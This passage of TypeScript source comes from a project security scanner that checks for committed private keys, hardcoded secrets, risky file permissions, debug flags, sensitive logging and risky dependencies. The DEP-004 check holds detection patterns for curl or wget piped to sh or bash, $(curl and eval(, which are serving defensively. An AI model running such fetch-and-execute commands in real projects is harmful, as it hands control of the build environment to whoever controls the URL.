      // an un-ignored node_modules). Do NOT report clean — a key could hide
      // in the unscanned portion. Fail-safe HIGH so the scan does not award a
      // false clean bill (adversarial-review finding, #250). A directory the
      // walk could not list is not a bound: SCAN-UNREAD-001 discloses it at
      // the exit-2 floor, and this finding takes the passed branch (#588).
      findings.push({
        checkId: 'CRED-002',
        name: 'Private Key Files',
        description: 'Private-key scan could not fully cover the project tree',
        category: 'credentials',
        severity: 'high',
        passed: false,
        message: 'Private-key scan incomplete — tree too large/deep to confirm no keys are present',
        file: '.',
        fixable: false,
        fix: `List candidate key files yourself: find . -type f \\( -name '*.pem' -o -name '*.key' \\) -not -path '*/node_modules/*'`,
        guidance: 'The project tree is too large or deep, or contains an un-ignored node_modules — so the scanner could not confirm no private keys are committed. Verify manually and ensure keys are outside the repo or in a secrets manager.',
      });
    } else if (this.coverage.unreadableInputs.directories === 0) {
      // #458 — "no private key files" is measured only over what the walk
      // listed. A directory it could not list makes that absence unmeasurable:
      // no verdict, rather than a pass with a caveat. SCAN-UNREAD-001 names
      // the directory and the remedy.
      findings.push({
        checkId: 'CRED-002',
        name: 'Private Key Files',
        description: 'Private key or certificate files found in project directory',
        category: 'credentials',
        severity: 'critical',
        passed: true,
        message: 'No private key files found in project directory',
        fixable: false,
        guidance: 'Private key files (.pem, .key) in a project directory are easily committed to git. Once pushed, the keys are compromised and must be rotated.',
      });
    }

    // CRED-003: Check package.json for hardcoded secrets
    let hasSecretsInPackageJson = false;
    const pkgReadCred003 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadCred003.state === 'read') {
      const content = pkgReadCred003.content;
      for (const { pattern } of CREDENTIAL_PATTERNS) {
        if (pattern.test(content)) {
          hasSecretsInPackageJson = true;
          break;
        }
      }
    }

    if (pkgReadCred003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'CRED-003', name: 'Secrets in package.json', description: 'package.json contains hardcoded secrets', category: 'credentials' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadCred003.state === 'read') {
      findings.push({
        checkId: 'CRED-003',
        name: 'Secrets in package.json',
        description: 'package.json contains hardcoded secrets',
        category: 'credentials',
        severity: 'critical',
        passed: !hasSecretsInPackageJson,
        message: hasSecretsInPackageJson
          ? 'package.json contains hardcoded secrets'
          : 'No secrets found in package.json',
        fixable: false,
        fix: hasSecretsInPackageJson ? 'opena2a protect . — migrates hardcoded secrets into the Secretless vault (local, keychain, 1Password, or HashiCorp Vault). Keys are injected at runtime; source files reference them by name only.' : undefined,
        guidance: 'package.json is always committed to git and published to npm. Secrets there are visible to anyone who installs or forks your package.',
      });
    }

    // CRED-004: Check for JWT secrets in config
    let hasJwtSecret = false;
    const configFiles = ['config.json', 'config.yaml', 'config.yml', 'settings.json'];
    // #458: one classified read per candidate file. Absent everywhere
    // => not-applicable; nothing read and something unread => no record (the
    // coverage ledger discloses it).
    const configFileReads: SubjectRead[] = [];
    for (const configFile of configFiles) {
      configFileReads.push(await readCheckSubject(path.join(targetDir, configFile)));
    }
    const configRead = combineSubjectReads(configFileReads);
    for (const configFileRead of configFileReads) {
      if (configFileRead.state === 'read') {
        const content = configFileRead.content;
        if (content.includes('jwt') && (content.includes('secret') || content.includes('key'))) {
          // Check if it's a hardcoded value (not env reference)
          if (!content.includes('${') && !content.includes('process.env')) {
            hasJwtSecret = true;
            break;
          }
        }
      }
    }

    if (configRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'CRED-004', name: 'JWT Secret in Config', description: 'JWT secret found hardcoded in configuration file', category: 'credentials' }, `config file (${configFiles.join(', ')})`, `None of ${configFiles.join(', ')} in the scanned tree, so there is no application configuration to inspect.`));
    } else if (configRead.state === 'read') {
      findings.push({
        checkId: 'CRED-004',
        name: 'JWT Secret in Config',
        description: 'JWT secret found hardcoded in configuration file',
        category: 'credentials',
        severity: 'critical',
        passed: !hasJwtSecret,
        message: hasJwtSecret
          ? 'JWT secret hardcoded in config'
          : 'No hardcoded JWT secrets found',
        fixable: false,
        fix: hasJwtSecret ? 'opena2a protect . — migrates hardcoded secrets into the Secretless vault (local, keychain, 1Password, or HashiCorp Vault). Keys are injected at runtime; source files reference them by name only.' : undefined,
        guidance: 'A hardcoded JWT secret lets anyone who reads the config forge valid authentication tokens and impersonate any user.',
      });
    }

    return findings;
  }

  private async checkPermissionsAdvanced(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // PERM-002: Check for executable config files
    const configFiles = ['config.json', ...ROOT_MCP_CONFIG_FILES, 'settings.json', '.env'];
    const executableConfigs: string[] = [];
    let perm002Unread = false;

    for (const file of configFiles) {
      try {
        const stats = await fs.stat(path.join(targetDir, file));
        const mode = stats.mode & 0o777;
        // #637 — directories always carry 0o111, so a DIRECTORY named after a
        // config file read as an "executable config" and failed control 2.2
        // while the content checks correctly classified the same path absent
        // (EISDIR). Only a regular file is an executable config file.
        if (stats.isFile() && mode & 0o111) {
          executableConfigs.push(file);
        }
      } catch (err) {
        // #458 — see PERM-001: not-there is measured absence, anything else is unread.
        const code = (err as NodeJS.ErrnoException).code ?? '';
        if (countsAsUnread(code)) {
          this.coverage.noteReadFailure(path.join(targetDir, file), code);
          perm002Unread = true;
        }
      }
    }

    if (executableConfigs.length > 0 || !perm002Unread) {
      findings.push({
        checkId: 'PERM-002',
        name: 'Executable Config Files',
        description: 'Configuration files have executable permission',
        category: 'permissions',
        severity: 'medium',
        passed: executableConfigs.length === 0,
        message: executableConfigs.length === 0
          ? 'No config files have executable permissions'
          : `Config files with executable permission: ${executableConfigs.join(', ')}`,
        fixable: true,
        fixed: false,
        details: executableConfigs.length > 0 ? { files: executableConfigs } : undefined,
        guidance: 'Executable config files can be run as scripts. An attacker who modifies a config file with execute permission can trick the system into running arbitrary code.',
      });
    }

    // PERM-003: Check for group-writable sensitive files
    const sensitiveFiles = ['.env', '.env.local', 'secrets.json', 'credentials.json'];
    const groupWritable: string[] = [];
    let perm003Unread = false;

    for (const file of sensitiveFiles) {
      try {
        const stats = await fs.stat(path.join(targetDir, file));
        const mode = stats.mode & 0o777;
        if (mode & 0o020) {
          groupWritable.push(file);
        }
      } catch (err) {
        // #458 — see PERM-001: not-there is measured absence, anything else is unread.
        const code = (err as NodeJS.ErrnoException).code ?? '';
        if (countsAsUnread(code)) {
          this.coverage.noteReadFailure(path.join(targetDir, file), code);
          perm003Unread = true;
        }
      }
    }

    if (groupWritable.length > 0 || !perm003Unread) {
      findings.push({
        checkId: 'PERM-003',
        name: 'Group-Writable Sensitive Files',
        description: 'Sensitive files have group write permission',
        category: 'permissions',
        severity: 'high',
        passed: groupWritable.length === 0,
        message: groupWritable.length === 0
          ? 'No sensitive files have group write permission'
          : `Group-writable sensitive files: ${groupWritable.join(', ')}`,
        fixable: true,
        fixed: false,
        details: groupWritable.length > 0 ? { files: groupWritable } : undefined,
        guidance: 'Group-writable sensitive files allow other users in the same group to modify credentials or inject malicious configuration values.',
      });
    }

    return findings;
  }

  private async checkEnvironmentSecurity(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // ENV-001: Check for development mode indicators
    let devModeEnabled = false;
    const envIndicators = ['NODE_ENV=development', 'DEBUG=true', 'DEV_MODE=true'];
    const envFiles = ['.env', '.env.local', 'config.json'];
    // #458: one classified read per candidate file, shared by ENV-001/002/003. Absent everywhere
    // => not-applicable; nothing read and something unread => no record (the
    // coverage ledger discloses it).
    const envFileReads: SubjectRead[] = [];
    for (const envFile of envFiles) {
      envFileReads.push(await readCheckSubject(path.join(targetDir, envFile)));
    }
    const envRead = combineSubjectReads(envFileReads);

    for (const envFileRead of envFileReads) {
      if (envFileRead.state === 'read') {
        const content = envFileRead.content;
        for (const indicator of envIndicators) {
          if (content.includes(indicator)) {
            devModeEnabled = true;
            break;
          }
        }
      }
    }

    if (envRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'ENV-001', name: 'Development Mode Enabled', description: 'Development mode indicators found in configuration', category: 'environment' }, `environment file (${envFiles.join(', ')})`, `None of ${envFiles.join(', ')} in the scanned tree, so there is no environment configuration to inspect.`));
    } else if (envRead.state === 'read') {
      findings.push({
        checkId: 'ENV-001',
        name: 'Development Mode Enabled',
        description: 'Development mode indicators found in configuration',
        category: 'environment',
        severity: 'medium',
        passed: !devModeEnabled,
        message: devModeEnabled
          ? 'Development mode enabled - ensure this is disabled in production'
          : 'No development mode indicators found',
        fixable: false,
        guidance: 'Development mode typically disables security features like CSRF protection, strict CORS, and error sanitization, leaving the application exposed in production.',
      });
    }

    // ENV-002: Check for debug flags
    let hasDebugFlags = false;
    const debugPatterns = ['DEBUG=', 'VERBOSE=true', 'LOG_LEVEL=debug', 'TRACE=true'];

    for (const envFileRead of envFileReads) {
      if (envFileRead.state === 'read') {
        const content = envFileRead.content;
        for (const pattern of debugPatterns) {
          if (content.includes(pattern)) {
            hasDebugFlags = true;
            break;
          }
        }
      }
    }

    if (envRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'ENV-002', name: 'Debug Flags Enabled', description: 'Debug or verbose logging flags are enabled', category: 'environment' }, `environment file (${envFiles.join(', ')})`, `None of ${envFiles.join(', ')} in the scanned tree, so there is no environment configuration to inspect.`));
    } else if (envRead.state === 'read') {
      findings.push({
        checkId: 'ENV-002',
        name: 'Debug Flags Enabled',
        description: 'Debug or verbose logging flags are enabled',
        category: 'environment',
        severity: 'low',
        passed: !hasDebugFlags,
        message: hasDebugFlags
          ? 'Debug flags enabled - may expose sensitive information in logs'
          : 'No debug flags detected',
        fixable: false,
        guidance: 'Debug and verbose logging flags can leak internal state, database queries, and credential values into log files or console output.',
      });
    }

    // ENV-003: Check for error verbosity settings
    let verboseErrors = false;
    const errorPatterns = ['SHOW_ERRORS=true', 'DISPLAY_ERRORS=true', 'STACK_TRACE=true'];

    for (const envFileRead of envFileReads) {
      if (envFileRead.state === 'read') {
        const content = envFileRead.content;
        for (const pattern of errorPatterns) {
          if (content.includes(pattern)) {
            verboseErrors = true;
            break;
          }
        }
      }
    }

    if (envRead.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'ENV-003', name: 'Verbose Error Messages', description: 'Configuration enables verbose error messages', category: 'environment' }, `environment file (${envFiles.join(', ')})`, `None of ${envFiles.join(', ')} in the scanned tree, so there is no environment configuration to inspect.`));
    } else if (envRead.state === 'read') {
      findings.push({
        checkId: 'ENV-003',
        name: 'Verbose Error Messages',
        description: 'Configuration enables verbose error messages',
        category: 'environment',
        severity: 'medium',
        passed: !verboseErrors,
        message: verboseErrors
          ? 'Verbose error messages enabled - may leak sensitive information'
          : 'Error verbosity settings are appropriate',
        fixable: false,
        guidance: 'Verbose error messages expose stack traces, file paths, and internal logic to attackers, making it easier to find exploitable weaknesses.',
      });
    }

    // ENV-004: Check for production environment validation
    let hasEnvValidation = false;
    const pkgReadEnv004 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadEnv004.state === 'read') {
      const pkgJson = pkgReadEnv004.content;
      hasEnvValidation = pkgJson.includes('dotenv') || pkgJson.includes('env-var') || pkgJson.includes('envalid');
    }

    if (pkgReadEnv004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'ENV-004', name: 'Environment Validation', description: 'No environment variable validation library detected', category: 'environment' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadEnv004.state === 'read') {
      findings.push({
        checkId: 'ENV-004',
        name: 'Environment Validation',
        description: 'No environment variable validation library detected',
        category: 'environment',
        severity: 'low',
        passed: hasEnvValidation,
        message: hasEnvValidation
          ? 'Environment validation library detected'
          : 'Consider using env validation (dotenv, envalid) to catch misconfigurations',
        fixable: false,
        guidance: 'Without environment validation, missing or malformed variables cause silent failures. A missing DB_HOST might fall back to an insecure default rather than failing fast.',
      });
    }

    return findings;
  }

  private async checkLoggingSecurity(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // LOG-001: Check for logging configuration
    let hasLoggingConfig = false;
    const pkgReadLog001 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadLog001.state === 'read') {
      const pkgJson = pkgReadLog001.content;
      hasLoggingConfig = pkgJson.includes('winston') || pkgJson.includes('pino') || pkgJson.includes('bunyan');
    }

    if (pkgReadLog001.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'LOG-001', name: 'Structured Logging', description: 'No structured logging library detected', category: 'logging' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadLog001.state === 'read') {
      findings.push({
        checkId: 'LOG-001',
        name: 'Structured Logging',
        description: 'No structured logging library detected',
        category: 'logging',
        severity: 'low',
        passed: hasLoggingConfig,
        message: hasLoggingConfig
          ? 'Structured logging library detected'
          : 'Consider using structured logging (winston, pino) for better security auditing',
        fixable: false,
        guidance: 'Unstructured console.log output is hard to filter, search, or redact. Structured logging makes it possible to automatically mask sensitive fields and detect anomalies.',
      });
    }

    // LOG-002: Check for sensitive data in log patterns
    //
    // #421 — this check MATCHES on file content, so it is evidence-based, not
    // advice. It must carry the path it matched: `filteredFindings` drops every
    // finding without a `file` ("concrete findings, not generic advice"), so a
    // pathless LOG-002 was scored and displayed as though it had never fired.
    // Recording the path is what makes the detection reach the output at all.
    // Matches the same four spellings the literal list did
    // (`console.log(password|apiKey|secret|token`), case-insensitively, with
    // two corrections:
    //
    //  - Applied to the ORIGINAL text. The previous form searched a
    //    `toLowerCase()` copy and reported an offset from it. `toLowerCase` is
    //    not length-preserving (U+0130 lowercases to two code units), so a
    //    file could shift its own reported line number — the finding fired
    //    while its `Verify:` command pointed at an innocent line.
    //  - A trailing identifier boundary. Without it `console.log(token` also
    //    matched `console.log(tokenCount)`, which is ordinary code. That never
    //    surfaced only because the finding was being dropped; resurrecting it
    //    without the boundary would ship the false positive.
    //
    // Literal prefix, a four-way literal alternation and a lookahead: no
    // nested quantifier, so it stays linear on untrusted input.
    const sensitiveLogCall = /console\.log\((?:password|apikey|secret|token)(?![A-Za-z0-9_$])/i;

    const sensitiveLogFiles: string[] = [];
    let sensitiveLogFile: string | undefined;
    let sensitiveLogLine: number | undefined;

    const dirReadLog002 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js'));
    if (dirReadLog002.state === 'read') {
      for (const file of dirReadLog002.entries) {
        // Extension list deliberately UNCHANGED here — widening it is #414,
        // which is blocked on this fix precisely because a widened read
        // produced no observable change while the finding was being dropped.
        if (file.endsWith('.ts') || file.endsWith('.js')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            // Walked line by line rather than split into an array: the content
            // is an untrusted file and `split('\n')` holds one string per line
            // live. This also yields the line number and the within-line offset
            // directly, which is what the string/comment test needs.
            let lineStart = 0;
            let lineNo = 1;
            while (lineStart <= content.length) {
              let nl = content.indexOf('\n', lineStart);
              if (nl === -1) nl = content.length;
              const lineText = content.slice(lineStart, nl);
              const m = sensitiveLogCall.exec(lineText);
              // A match inside a string literal or a comment is text, not a
              // log call — `// console.log(password) - removed` and a help
              // string quoting the bad pattern are both documentation. Reuses
              // the helper NEMO-009 already applies for exactly this.
              if (m && !isMatchInsideStringLiteral(lineText, m.index)) {
                sensitiveLogFiles.push(file);
                if (sensitiveLogFile === undefined) {
                  sensitiveLogFile = file;
                  sensitiveLogLine = lineNo;
                }
                break;
              }
              if (nl === content.length) break;
              lineStart = nl + 1;
              lineNo++;
            }
          } catch {}
        }
      }
    }

    const sensitiveInLogs = sensitiveLogFile !== undefined;

    if (dirReadLog002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'LOG-002', name: 'Sensitive Data in Logs', description: 'Potential sensitive data being logged', category: 'logging' }, 'source files (.ts, .js)', 'No .ts or .js files in the scanned tree, so there is no source to inspect.'));
    } else if (dirReadLog002.state === 'read') {
      findings.push({
        checkId: 'LOG-002',
        name: 'Sensitive Data in Logs',
        description: 'Potential sensitive data being logged',
        category: 'logging',
        severity: 'high',
        passed: !sensitiveInLogs,
        message: sensitiveInLogs
          ? 'Code may be logging sensitive data - review console.log statements'
          : 'No obvious sensitive data logging patterns found',
        // Only set when the check actually matched. A passed LOG-002 stays
        // pathless: it has no evidence to point at.
        file: sensitiveLogFile,
        // Cited ONLY when a single file matched. `.hmaignore` can re-point a
        // multi-file finding onto a surviving path (#280, `retainAfterPathSuppression`)
        // and that re-point moves `file` without moving `line` — so a line from
        // the ignored file would be printed against the surviving one, and
        // `Verify: sed -n '5p' z.js` would print nothing. No line is better than
        // a line that sends the reader somewhere the match is not.
        line: sensitiveLogFiles.length === 1 ? sensitiveLogLine : undefined,
        // EVERY matching file, not just the cited one. `.hmaignore` suppression
        // keys on all covered paths (#280), so listing one path here would let a
        // single ignored file delete a finding that also covers un-ignored ones.
        ...(sensitiveLogFiles.length > 0 ? { details: { files: sensitiveLogFiles } } : {}),
        fixable: false,
        guidance: 'Passwords, API keys, and tokens logged to console or files persist in log aggregators and crash reports, where they can be harvested by anyone with log access.',
      });
    }

    // LOG-003: Check for log file permissions
    const logFiles = ['app.log', 'error.log', 'debug.log', 'access.log'];
    const worldReadableLogs: string[] = [];
    let log003Unread = false;

    for (const logFile of logFiles) {
      try {
        const stats = await fs.stat(path.join(targetDir, logFile));
        const mode = stats.mode & 0o777;
        if (mode & 0o004) {
          worldReadableLogs.push(logFile);
        }
      } catch (err) {
        // #458 — see PERM-001: not-there is measured absence, anything else is unread.
        const code = (err as NodeJS.ErrnoException).code ?? '';
        if (countsAsUnread(code)) {
          this.coverage.noteReadFailure(path.join(targetDir, logFile), code);
          log003Unread = true;
        }
      }
    }

    if (worldReadableLogs.length > 0 || !log003Unread) {
      findings.push({
        checkId: 'LOG-003',
        name: 'Log File Permissions',
        description: 'Log files have overly permissive permissions',
        category: 'logging',
        severity: 'medium',
        passed: worldReadableLogs.length === 0,
        message: worldReadableLogs.length === 0
          ? 'No world-readable log files found'
          : `World-readable log files: ${worldReadableLogs.join(', ')}`,
        fixable: true,
        fixed: false,
        guidance: 'World-readable log files let any local user read application logs, which often contain request details, internal errors, and sometimes credentials.',
      });
    }

    // LOG-004: Check for audit logging capability
    let hasAuditLogging = false;
    const pkgReadLog004 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadLog004.state === 'read') {
      const pkgJson = pkgReadLog004.content;
      hasAuditLogging = pkgJson.includes('audit') || pkgJson.includes('morgan') || pkgJson.includes('express-winston');
    }

    if (pkgReadLog004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'LOG-004', name: 'Audit Logging', description: 'No audit logging capability detected', category: 'logging' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadLog004.state === 'read') {
      findings.push({
        checkId: 'LOG-004',
        name: 'Audit Logging',
        description: 'No audit logging capability detected',
        category: 'logging',
        severity: 'medium',
        passed: hasAuditLogging,
        message: hasAuditLogging
          ? 'Audit logging capability detected'
          : 'Consider implementing audit logging for security events',
        fixable: false,
        guidance: 'Without audit logging, there is no record of who accessed what or when. Incident response becomes guesswork without a trail of security-relevant events.',
      });
    }

    return findings;
  }

  private async checkDependencySecurity(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // DEP-001: Check for package-lock.json
    // The SUBJECT is the package manifest: a tree with no package.json
    // declares no dependencies to lock, so it reads not-applicable exactly
    // as DEP-002/DEP-003 do (#636). A manifest without a lock file is the
    // finding (an absent-mitigation advisory whose `file` names the path the
    // fix creates). Content reads rather than `fs.access` so an unreadable
    // candidate reaches the coverage ledger; the loop stops at the first
    // lock file it can read.
    const pkgReadDep001 = await readCheckSubject(path.join(targetDir, 'package.json'));
    const lockFileProbes: SubjectRead[] = [];
    if (pkgReadDep001.state === 'read') {
      for (const lockFile of ['package-lock.json', 'yarn.lock', 'pnpm-lock.yaml']) {
        const probe = await readCheckSubject(path.join(targetDir, lockFile));
        lockFileProbes.push(probe);
        if (probe.state === 'read') break;
      }
    }
    const hasLockFile = lockFileProbes.some((probe) => probe.state === 'read');

    if (pkgReadDep001.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'DEP-001', name: 'Dependency Lock File', description: 'No dependency lock file found', category: 'dependencies' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadDep001.state === 'read' && (hasLockFile || lockFileProbes.every((probe) => probe.state === 'absent'))) {
      const dep001: SecurityFindingDraft = {
        checkId: 'DEP-001',
        name: 'Dependency Lock File',
        description: 'No dependency lock file found',
        category: 'dependencies',
        severity: 'medium',
        passed: hasLockFile,
        message: hasLockFile
          ? 'Dependency lock file present'
          : 'No lock file found - dependency versions may vary between installs',
        fixable: false,
        guidance: 'Without a lock file, npm install can resolve to different package versions on different machines, including versions with known vulnerabilities or supply-chain backdoors.',
      };
      if (!hasLockFile) {
        // Absent-mitigation advisory: `file` is the path the fix creates.
        dep001.file = 'package-lock.json';
      }
      findings.push(dep001);
    }

    // DEP-002: Check for known vulnerable packages
    const vulnerablePackages = ['event-stream', 'flatmap-stream', 'eslint-scope@3.7.2'];
    let hasVulnerablePackage = false;

    const pkgReadDep002 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadDep002.state === 'read') {
      const pkgJson = pkgReadDep002.content;
      for (const pkg of vulnerablePackages) {
        if (pkgJson.includes(pkg.split('@')[0])) {
          hasVulnerablePackage = true;
          break;
        }
      }
    }

    if (pkgReadDep002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'DEP-002', name: 'Known Vulnerable Packages', description: 'Package.json may contain known vulnerable packages', category: 'dependencies' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadDep002.state === 'read') {
      findings.push({
        checkId: 'DEP-002',
        name: 'Known Vulnerable Packages',
        description: 'Package.json may contain known vulnerable packages',
        category: 'dependencies',
        severity: 'critical',
        passed: !hasVulnerablePackage,
        message: hasVulnerablePackage
          ? 'Potentially vulnerable package detected - run npm audit'
          : 'No known vulnerable packages in direct dependencies',
        fixable: false,
        guidance: 'These packages have confirmed supply-chain compromises (e.g., event-stream injected a cryptocurrency-stealing payload). Remove or replace them immediately.',
      });
    }

    // DEP-003: Check for wildcard versions
    let hasWildcardVersions = false;
    const pkgReadDep003 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadDep003.state === 'read') {
      // A present but unparseable manifest keeps today's verdict.
      try {
        const pkgJson = pkgReadDep003.content;
        const pkg = JSON.parse(pkgJson);
        const allDeps = { ...pkg.dependencies, ...pkg.devDependencies };
        for (const [, version] of Object.entries(allDeps)) {
          if (version === '*' || version === 'latest') {
            hasWildcardVersions = true;
            break;
          }
        }
      } catch {}
    }

    if (pkgReadDep003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'DEP-003', name: 'Wildcard Dependency Versions', description: 'Package.json uses wildcard or latest versions', category: 'dependencies' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadDep003.state === 'read') {
      findings.push({
        checkId: 'DEP-003',
        name: 'Wildcard Dependency Versions',
        description: 'Package.json uses wildcard or latest versions',
        category: 'dependencies',
        severity: 'high',
        passed: !hasWildcardVersions,
        message: hasWildcardVersions
          ? 'Wildcard versions detected - pin dependencies for reproducible builds'
          : 'All dependency versions are properly specified',
        fixable: false,
        guidance: 'Wildcard (*) or "latest" versions accept any future release, including ones compromised by supply-chain attacks. Pin versions and use a lock file.',
      });
    }

    // DEP-004: Check for npm scripts security
    let hasDangerousScripts = false;
    const dangerousScriptRegexes = [
      new HeadTailRegExp(/curl\b.*\|\s*sh/i),     // curl ... | sh (with anything between)
      new HeadTailRegExp(/curl\b.*\|\s*bash/i),   // curl ... | bash
      new HeadTailRegExp(/wget\b.*\|\s*sh/i),     // wget ... | sh
      new HeadTailRegExp(/wget\b.*\|\s*bash/i),   // wget ... | bash
      /\beval\s*\(/,             // eval(
      /\$\(curl\b/,             // $(curl
      /\$\(wget\b/,             // $(wget
    ];
    const pkgJsonPath = path.join(targetDir, 'package.json');
    const pkgReadDep004 = await readCheckSubject(pkgJsonPath);
    // The line of the first script that matched, located by its key under
    // `scripts` and checked against its value.
    let dangerousScriptLine: number | undefined;
    if (pkgReadDep004.state === 'read') {
      // A present but unparseable manifest keeps today's verdict.
      try {
        const pkgJson = pkgReadDep004.content;
        const pkg = JSON.parse(pkgJson);
        if (pkg.scripts) {
          for (const [name, script] of Object.entries(pkg.scripts)) {
            if (typeof script === 'string') {
              for (const pattern of dangerousScriptRegexes) {
                if (pattern.test(script)) {
                  if (!hasDangerousScripts) dangerousScriptLine = lineOfJsonValue(pkgJson, ['scripts', name], script);
                  hasDangerousScripts = true;
                  break;
                }
              }
            }
          }
        }
      } catch {}
    }

    if (pkgReadDep004.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'DEP-004', name: 'Dangerous npm Scripts', description: 'npm scripts contain potentially dangerous commands', category: 'dependencies' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadDep004.state === 'read') {
      findings.push({
        checkId: 'DEP-004',
        name: 'Dangerous npm Scripts',
        description: 'npm scripts contain potentially dangerous commands',
        category: 'dependencies',
        severity: 'critical',
        passed: !hasDangerousScripts,
        file: hasDangerousScripts ? 'package.json' : undefined,
        ...(hasDangerousScripts && dangerousScriptLine !== undefined ? { line: dangerousScriptLine } : {}),
        message: hasDangerousScripts
          ? 'Dangerous patterns in npm scripts (curl|sh, eval) - review carefully'
          : 'npm scripts appear safe',
        fixable: false,
        fix: hasDangerousScripts
          ? 'Remove the curl|sh or wget|sh pattern from package.json scripts. Replace with a pinned package install: npm install --save-exact "${PACKAGE:?set PACKAGE to the package the script installs}"  or vendor the script with a pinned checksum.'
          : undefined,
        guidance: 'Scripts that pipe curl/wget to sh execute arbitrary remote code during npm install. An attacker who compromises the URL controls your build environment.',
      });
    }

    return findings;
  }

  private async checkAuthSecurity(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // AUTH-001: Check for auth configuration
    let hasAuthConfig = false;
    const authIndicators = ['auth', 'authentication', 'passport', 'jwt', 'session'];

    const pkgReadAuth001 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadAuth001.state === 'read') {
      const pkgJson = pkgReadAuth001.content;
      for (const indicator of authIndicators) {
        if (pkgJson.toLowerCase().includes(indicator)) {
          hasAuthConfig = true;
          break;
        }
      }
    }

    if (pkgReadAuth001.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'AUTH-001', name: 'Authentication Configuration', description: 'No authentication library or configuration detected', category: 'authentication' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadAuth001.state === 'read') {
      findings.push({
        checkId: 'AUTH-001',
        name: 'Authentication Configuration',
        description: 'No authentication library or configuration detected',
        category: 'authentication',
        severity: 'medium',
        passed: hasAuthConfig,
        message: hasAuthConfig
          ? 'Authentication configuration detected'
          : 'No authentication library detected - ensure endpoints are protected',
        fixable: false,
        guidance: 'Without authentication, any network-reachable client can access your API endpoints, including reading data, triggering actions, and modifying state.',
      });
    }

    // AUTH-002: Check for rate limiting
    let hasRateLimiting = false;
    const pkgReadAuth002 = await readCheckSubject(path.join(targetDir, 'package.json'));
    if (pkgReadAuth002.state === 'read') {
      const pkgJson = pkgReadAuth002.content;
      hasRateLimiting = pkgJson.includes('rate-limit') || pkgJson.includes('express-rate-limit') || pkgJson.includes('bottleneck');
    }

    if (pkgReadAuth002.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'AUTH-002', name: 'Rate Limiting', description: 'No rate limiting library detected', category: 'authentication' }, 'package.json', 'No package.json in the scanned tree, so there is no dependency manifest to inspect.'));
    } else if (pkgReadAuth002.state === 'read') {
      findings.push({
        checkId: 'AUTH-002',
        name: 'Rate Limiting',
        description: 'No rate limiting library detected',
        category: 'authentication',
        severity: 'high',
        passed: hasRateLimiting,
        message: hasRateLimiting
          ? 'Rate limiting library detected'
          : 'No rate limiting detected - API may be vulnerable to abuse',
        fixable: false,
        guidance: 'Without rate limiting, attackers can brute-force credentials, scrape data, or exhaust resources with automated requests at no cost.',
      });
    }

    // AUTH-003: Check for session security
    let hasSecureSessions = false;
    const sessionIndicators = ['express-session', 'cookie-session', 'secure: true', 'httpOnly: true'];

    const dirReadAuth003 = await readSourceCheckDir(targetDir, () => this.sourceCheckFiles(targetDir), (file) => file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json'));
    if (dirReadAuth003.state === 'read') {
      for (const file of dirReadAuth003.entries) {
        if (file.endsWith('.ts') || file.endsWith('.js') || file.endsWith('.json')) {
          try {
            const content = await fs.readFile(path.join(targetDir, file), 'utf-8');
            for (const indicator of sessionIndicators) {
              if (content.includes(indicator)) {
                hasSecureSessions = true;
                break;
              }
            }
          } catch {}
        }
      }
    }

    if (dirReadAuth003.state === 'absent') {
      findings.push(notApplicableRecord({ checkId: 'AUTH-003', name: 'Secure Session Configuration', description: 'Session security configuration not detected', category: 'authentication' }, 'source or config files (.ts, .js, .json)', 'No .ts or .js files in the scanned tree and no .json files at the scanned root, so there is nothing to inspect.'));
    } else if (dirReadAuth003.state === 'read') {
      findings.push({
        checkId: 'AUTH-003',
        name: 'Secure Session Configuration',
        description: 'Session security configuration not detected',
        category: 'authentication',
